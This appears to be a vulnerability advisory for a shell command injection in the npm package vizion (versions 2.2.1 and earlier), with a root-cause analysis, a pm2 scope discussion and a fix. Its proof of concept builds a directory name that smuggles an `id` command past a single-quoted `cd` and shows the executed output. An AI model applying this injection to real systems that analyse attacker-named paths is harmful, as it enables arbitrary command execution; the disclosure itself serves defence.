# OS Command Injection in vizion (npm) <= 2.2.1 via the `folder` argument

- **Package:** vizion — https://www.npmjs.com/package/vizion — https://github.com/keymetrics/vizion
- **Affected:** all versions up to and including 2.2.1 (latest, 2021). ~1.1M weekly downloads, almost all as a dependency of pm2 <= 6.x.
- **CWE:** CWE-78
- **Suggested CVSS 3.1:** 7.3 — AV:L/AC:L/PR:L/UI:R/S:U/C:H/I:H/A:H (attacker must control the name of a directory that is later analysed). Higher where an application passes a client-chosen repository path.
- **Discovered by:** Thales Matheus Vasconcelos (@0xVyper)

## Root cause

Every git/hg/svn operation is built as a shell string by `lib/cliCommand.js` and run with `child_process.exec`:

```js
// UNIX
function cdToPath(folder) { return "cd '" + folder + "'"; }   // quote not escaped
// commands joined with ";"  ->  cd '<folder>';LC_ALL=en_US.UTF-8 git status -s
```

A single quote in `folder` closes the quoted string and the rest of the directory name runs as shell commands. Because commands are joined with `;`, the injected command runs even though the `cd` fails. (Windows: same with `cd "<folder>"` and `&&`.)

Reached through the public API `analyze`, `isUpToDate`, `update`, `revertTo`, `prev`, `next` (`{folder}`). The earlier fix that added a hex check on `revision` in `revertTo` did not cover `folder`.

Precondition: `<folder>/.git` (or `.hg`/`.svn`) exists and, for git, has at least one commit — i.e. any normal repository whose path contains a single quote.

## PoC (`poc/poc-lib.js`)

```js
const evil = path.join(base, "repo'; id > vizion-pwned.txt; echo '");   // a directory name
fs.mkdirSync(evil); execSync("git init -q && git commit -q --allow-empty -m init", { cwd: evil });
vizion.analyze({ folder: evil }, () => {});   // -> vizion-pwned.txt contains output of `id`
```

Result (vizion 2.2.1, Node 23.9, Linux, 3/3 runs):
```
[+] vizion.analyze executed injected command: uid=1000(user) [redacted]
```

## Ecosystem notes (honest scope)

- **pm2 <= 6.0.14** depends on vizion ~2.2.1, but its automatic git parsing is disabled by default (`ENABLE_GIT_PARSING: false`), so a default pm2 daemon does not reach the sink. Tested: pm2 6.0.14 start in a crafted directory did not execute. The `pm2 pull/reset/forward/backward` paths need versioning data that is only collected when parsing is enabled.
- **pm2 >= 7.0.0** replaced vizion with an embedded rewrite that uses `execFile` (not affected).
- Impact therefore applies to direct users of vizion (deploy dashboards, CI helpers, repo browsers) that analyse paths an attacker can name, e.g. uploaded/cloned project directories.

## Fix

Use `execFile(cmd, args, { cwd: folder })` instead of `cd '<folder>'; <cmd>` through a shell — exactly what pm2 7 did in its embedded copy.

## Prior reports

No GHSA/OSV advisory for vizion (checked 2026-12-17). pm2 4.5.3 changelog mentions a "Snyk CVE" fixed by bumping vizion to 2.2.1; that concerned an earlier vector, and 2.2.1 is still vulnerable through `folder`.
